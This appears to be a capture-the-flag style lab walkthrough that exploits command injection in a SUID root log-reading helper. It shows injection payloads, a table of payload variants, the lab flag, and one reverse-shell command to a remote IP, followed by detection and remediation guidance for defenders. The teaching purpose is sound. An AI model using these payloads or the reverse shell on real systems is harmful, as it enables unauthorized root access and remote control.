# C01 · Station D — Command Injection in a Custom SUID Binary · ★★☆☆

> **Chapter:** [[Chapter-01-Overview]] · **Previous:** [[C01-Station-C-PATH-Hijack]] · **Next:** [[C01-Station-E-Shared-Object-Hijack]]
> **Host:** `hollow-fileproc-01` · **Target binary:** `/usr/local/bin/logreader` (SUID root)
> **In one line:** The SUID tool pastes your argument straight into a shell command. We paste in a `;` and bolt on `/bin/bash` — the shell happily runs both commands as root.

> **Jargon kit — skim this once:**
> - **SUID bit** (`-rws` in `ls -l`) — when this file runs, the process acts as the file's **owner** (root), not the caller (you).
> - **`argv` / `argv[1]`** — the array of command-line words the program receives. `argv[0]` is the program's own name; `argv[1]` is the first thing *you* typed after it.
> - **`system(3)`** — a C library function that does **not** run the command directly. It launches `/bin/sh -c "<string>"` and lets the shell parse the string. That's what makes a shell involved at all.
> - **Shell metacharacter** — a character the shell treats as code, not text: `;` `|` `&&` `||` `$(…)` `` `…` ``. They split, chain, or substitute commands.
> - **Command injection (CWE-78)** — the bug class where a program pastes user input into a command line, letting the user bolt on commands of their own.

The sudo-script cousin of this bug is [[C03-Station-E-Eval-Injection]] — same root cause (user text parsed as shell code), different privilege source.

---

## 1. Mission brief

Hollow's `hollow-fileproc-01` ships with `logreader` — an in-house helper the on-call engineer uses to tail a log file without `sudo`. It's SUID root because `/var/log/*` is otherwise off-limits to normal users. The contractor who wrote it was in a rush and did the obvious thing: build a command string, hand it to `system()`, done. You know what "the obvious thing" usually costs. Get the argument to carry more than a filename, and ride it to root.

---

## 2. Recon

### 2.1 Find every SUID file

```bash
labuser1@target-suid:~$ find / -perm -4000 -type f 2>/dev/null
/usr/local/bin/suid-find
/usr/local/bin/suid-python
/usr/local/bin/logstats
/usr/local/bin/logreader       # ← Station D
/usr/local/bin/report
/usr/bin/su
/usr/bin/sudo
/usr/bin/passwd
...
```

| Flag | Meaning |
|---|---|
| `-perm -4000` | "has at least the SUID bit set" (leading `-` means "at least these bits") |
| `-type f` | regular files only |
| `2>/dev/null` | drop "Permission denied" noise |

The five binaries under `/usr/local/bin/` are the lab's custom tools. `logreader` is this station.

### 2.2 Confirm SUID root

```bash
labuser1@target-suid:~$ ls -l /usr/local/bin/logreader
-rwsr-xr-x 1 root root 16248 ... /usr/local/bin/logreader
```

The **`s`** in the owner-execute slot is the SUID bit. Owner is `root`. Running this file bumps the process's identity to root.

### 2.3 Talk to it

Start with no arguments to learn its shape:

```bash
labuser1@target-suid:~$ /usr/local/bin/logreader
usage: /usr/local/bin/logreader <logfile>
```

One positional argument. Try a benign one:

```bash
labuser1@target-suid:~$ /usr/local/bin/logreader test
/bin/cat: /var/log/test: No such file or directory
```

That error is gold. It tells you *how* the binary builds its command: it prepends `/var/log/` to your input and hands the result to `/bin/cat` — you just leaked the whole command shape without touching a disassembler.

Confirm with the strings baked into the binary:

```bash
labuser1@target-suid:~$ strings /usr/local/bin/logreader | grep -E '/var/log|usage:'
/bin/cat /var/log/%s
usage: %s <logfile>
```

Two red-flag words together. `/bin/cat /var/log/%s` is a **format string** — the `%s` is a slot where `argv[1]` gets pasted (via `snprintf`). If that whole line is then run through a shell, anything you pack into `argv[1]` lands verbatim inside a sentence the shell will parse.

Triple-confirmed: the error, the strings, the usage line all point at the same shape.

---

## 3. The flaw

**`logreader` runs as root, pastes your argument straight into a shell command, and executes it with `system()`** — no quoting, no validation, no escape.

---

## 4. The exploit — see it first

### The flow

```mermaid
flowchart LR
    A["<b>You run</b><br/>logreader 'x; /bin/bash'"] --> B["<b>kernel</b><br/>SUID + setuid(0)<br/>uid = 0"]
    B --> C["<b>logreader</b> (uid=0)<br/>snprintf builds:<br/>'/bin/cat /var/log/x; /bin/bash'"]
    C --> D["<b>system()</b><br/>runs /bin/sh -c '…'<br/>on the full string"]
    D --> E{"<b>/bin/sh</b> parses<br/>sees ';'<br/>→ TWO commands"}
    E -->|"cmd 1 (fails, no file)"| F["cat /var/log/x"]
    E -->|"cmd 2 (runs as root)"| G["<b>/bin/bash</b><br/>root shell"]
    style A fill:#c0392b,stroke:#e74c3c,stroke-width:3px,color:#ffffff
    style E fill:#f39c12,stroke:#f1c40f,stroke-width:3px,color:#ffffff
    style G fill:#27ae60,stroke:#2ecc71,stroke-width:3px,color:#ffffff
```

### BEFORE / AFTER

```bash
# BEFORE — a benign filename
labuser1@target-suid:~$ /usr/local/bin/logreader test
/bin/cat: /var/log/test: No such file or directory

# AFTER — add a ';' and bolt on /bin/bash
labuser1@target-suid:~$ /usr/local/bin/logreader 'x; /bin/bash'
/bin/cat: /var/log/x: No such file or directory
root@target-suid:/home/labuser1# id
uid=0(root) gid=0(root) groups=0(root),1001(labuser1)
```

One `;` is the entire exploit. The first command fails harmlessly (no file). The second is your root shell.

### One-line mechanic

**`system("…" + argv[1])` with no quoting = your input is shell code.** The `;` in your argument ends one command; everything after it is a new command the shell runs — and the process is root.

### Full commands

**1. Fire the payload.** Wrap it in **single quotes** so *your* shell doesn't eat the `;` before `logreader` sees it:

```bash
labuser1@target-suid:~$ /usr/local/bin/logreader 'x; /bin/bash'
```

**2. Confirm root.**

```bash
root@target-suid:/home/labuser1# id
uid=0(root) gid=0(root) groups=0(root),1001(labuser1)
```

**3. Read the flag.**

```bash
root@target-suid:/home/labuser1# cat /root/flag.txt
R2R{su1d_b1ts_are_forever_check_your_perms}
```

Done. You are root.

### Payload variations

Any shell metacharacter that terminates or branches a command works. Try them until you understand *why*:

| Payload | What the shell does | Works here? |
|---|---|:-:|
| `'x; /bin/bash'` | Run `cat`, then run bash (sequence). | yes |
| `'x \| /bin/bash'` | Pipe `cat`'s output into bash — bash still launches. | yes |
| `'x && /bin/bash'` | Run bash **only if** `cat` succeeded. `cat` fails → bash skipped. | no |
| `'x \|\| /bin/bash'` | Run bash **only if** `cat` failed. `cat` fails → bash runs. | yes |
| `'$(/bin/bash)'` | Command substitution: run bash first, use its output as a filename. | yes |
| `` '`/bin/bash`' `` | Backtick form, same idea. | yes |

The `;` form is the canonical teaching case because it's the simplest. The important point is that **every one of these** is a normal shell feature that `system()` cheerfully inherits.

---

## 5. Why it works

**One-line mechanic:** `system()` is a shell call. The shell parses `;`. Your filename is shell code.

Three facts stack to give you root:

1. **SUID + `setuid(0)` = fully root.** The binary is SUID root, so on `execve` the kernel sets its effective UID to 0. The binary's first lines are `setuid(0); setgid(0);` — that promotes the **real** UID and GID to 0 too. Every child it spawns is born fully root.
2. **`system()` always goes through a shell.** `system("…")` is really `fork + exec("/bin/sh", "-c", "…")`. The shell gets the full string and parses it — `;`, `|`, `&&`, `$(…)`, globs, redirections, all of it.
3. **`snprintf` is a string paste, not a quote-safe interpolation.** The binary builds `/bin/cat /var/log/%s` with `argv[1]` filling the `%s`. Whatever you put in `argv[1]` ends up inside a sentence the shell will run.

Combined: your "filename" becomes a second command inside a root process.

### Timeline

| T | Who | What |
|:-:|---|---|
| 0 | labuser1 | `/usr/local/bin/logreader 'x; /bin/bash'` |
| 1 | kernel | execs `logreader`; SUID sets **euid=0**; real UID still 1001 |
| 2 | logreader | `setuid(0); setgid(0);` → **real UID = 0, effective UID = 0**. Fully root. |
| 3 | logreader | `snprintf` builds `/bin/cat /var/log/x; /bin/bash` |
| 4 | logreader | `system(cmd)` → fork + exec `/bin/sh -c "/bin/cat /var/log/x; /bin/bash"` |
| 5 | /bin/sh | parses the string, sees `;`, splits into two commands |
| 6 | /bin/sh | cmd 1: `cat /var/log/x` → prints the "No such file" error |
| 7 | /bin/sh | cmd 2: `/bin/bash` → interactive shell, still root |
| 8 | you | `id` says `uid=0(root)`; read the flag |

**Why `-p` on bash isn't needed here (unlike [[C01-Station-A-GTFOBins-find]]).** Bash resets its effective UID back to the real UID on startup **only when the two differ**. In Station A, `find` leaves real=1001, effective=0, so bash without `-p` would drop back to UID 1001. In Station D, `setuid(0)` already equalized both to 0 — there's nothing left to drop. Writing `/bin/bash -p` still works; it's just belt-and-braces. Reading the source (or a `strings` dump) tells you which case you're in.

---

## 6. Pitfalls

1. **Forgetting to quote the argument.** `logreader x; /bin/bash` runs `x` in **your own** shell first, then runs `logreader` with no arguments. Always wrap the payload in `'single quotes'`.
2. **Using double quotes with `$(...)` or backticks.** `"x; $(id)"` expands `$(id)` in *your* shell before `logreader` sees it. For anything containing `$`, backticks, or `!`, use single quotes.
3. **Reaching for `LD_PRELOAD` first.** Reflex says "ship a malicious library, preload it." The loader ignores `LD_PRELOAD` and `LD_LIBRARY_PATH` on SUID binaries. That attack belongs on [[C01-Station-E-Shared-Object-Hijack]], and even there it works via a baked-in library path, not the environment.
4. **Thinking a non-interactive shell is useless.** If you got here from something without a terminal attached, `/bin/bash` may exit at once. Pivot to a reverse shell:
   ```bash
   /usr/local/bin/logreader 'x; /bin/bash -c "bash -i >& /dev/tcp/10.10.14.2/4444 0>&1"'
   ```
5. **Expecting the exploit to persist across rebuilds.** `docker compose up -d --build --force-recreate target-suid` wipes the box. Your flag read still counts; next session, start over.

---

## 7. Blue team: detect

### Static review — spot it in the source

Shell-exec next to string concatenation is the fingerprint:

```bash
grep -rnE 'system\(|popen\(|execlp?\(' /path/to/source 2>/dev/null
```

| Flag | Meaning |
|---|---|
| `-r` | recurse into subdirectories |
| `-n` | print line numbers |
| `-E` | extended regex (lets you use `\|` for alternation) |

If the string handed to one of those calls is built with `snprintf`, `strcat`, `strcpy`, or `sprintf` from user input, you have an injection. Semgrep catches it too:

```bash
semgrep --config p/command-injection /path/to/source
```

### Binary audit — spot it without source

A SUID binary that both calls a shell *and* embeds a `%s` in a command template is an injection target with very high probability:

```bash
for b in $(find / -perm -4000 -type f 2>/dev/null); do
  strings "$b" 2>/dev/null | grep -qE '^/bin/.*%[sd]' \
    && echo "SUSPECT format-string-to-shell: $b"
done
```

`logreader` lights up because `/bin/cat /var/log/%s` matches.

### Runtime — catch it as it fires

An `auditd` rule on the SUID helper, watching every `execve` that fires from it:

```
-a always,exit -F arch=b64 -S execve -F path=/usr/local/bin/logreader -k suid_logreader
```

Hunt the tag after an incident:

```bash
ausearch -k suid_logreader --start today
```

A legitimate `logreader` call execs `/bin/sh` and `cat`, then exits. An exploited one execs `/bin/sh`, then `/bin/bash`, then `id`, `cat /root/flag.txt`, maybe `nc`. The anomaly jumps out.

---

## 8. Blue team: fix

### Immediate — strip the SUID bit

```bash
chown root:root /usr/local/bin/logreader
chmod 0755 /usr/local/bin/logreader
```

Expected after:

```
-rwxr-xr-x 1 root root ... /usr/local/bin/logreader
```

If the tool isn't needed at all, delete it.

### Structural — fix the code

The bug isn't "the SUID bit" — it's "trusting the caller's text as code." Any one of these kills it:

- **Skip the shell entirely.** Replace `system()` with `execve()` plus an **argument vector**, where each piece is a distinct slot the shell cannot re-split:
  ```c
  char *args[] = { "/bin/cat", path, NULL };
  execve("/bin/cat", args, envp);
  ```
- **Validate the input.** Reject anything containing `/`, `..`, `;`, `|`, `` ` ``, `$`, `&`, newline, or NUL. Reject anything over a sane length.
- **Don't shell out at all.** Open the file with `openat(dirfd, name, O_RDONLY | O_NOFOLLOW)` where `dirfd` is an already-opened handle to `/var/log/`, then copy the bytes out yourself. No shell, no `cat`, no injection surface.
- **Drop root as soon as you can.** `logreader` only needs root long enough to open the file. After that, use `setresuid(real, real, real)` so the rest of the program (and any shell it spawns) is a normal user.

### Keep it from recurring

Inventory the SUID surface once, diff on every build:

```bash
find / -perm -4000 -type f 2>/dev/null | sort > /etc/suid.baseline
# in CI, after every image build:
diff /etc/suid.baseline <(find / -perm -4000 -type f 2>/dev/null | sort) || fail
```

Mount user-writable filesystems `nosuid` (`/home`, `/tmp`, `/var/tmp`) so a planted SUID binary there is inert, even if an operator fat-fingers a `chmod`.

---

## 9. What you learned

- **Any shell-exec of user text is a command-injection primitive.** `system()`, `popen()`, Python's `os.system`, Node's `child_process.exec`, shell scripts with unquoted `$VAR`, cron jobs that `source` writable files — same bug class, same payload shape. [[C02-Station-A-Writable-Cron-Script]] and [[C02-Station-B-Writable-Sourced-Config]] hit the same wall from a different angle; [[C03-Station-E-Eval-Injection]] is the sudo-script version.
- **`system()` is a shell call, not a function call.** If a tool reaches `system()` with any input that originated with a user, assume shell metacharacters work until you've proved otherwise.
- **SUID + `setuid(0)` = full root.** No `-p` on bash needed. Compare [[C01-Station-A-GTFOBins-find]], where `find` never calls `setuid`, so you do. Reading the binary tells you which case you're in.
- **Fix the shape of the code, not just the bit.** `chmod u-s` closes this one door; replacing `system()` with an `execve` vector closes every door of that shape in the program. See [[SUID-Privesc-Reference]] for the universal remediation table.
- **Recon pays.** You decoded the flaw from an error message, a `strings` dump, and a usage line — before firing a single exploit. That habit scales: in bigger engagements, it's how you pick which of twenty candidates is worth the swing. [[Blue-Team-Playbook]] has the detection and baselining rules every defender should ship.
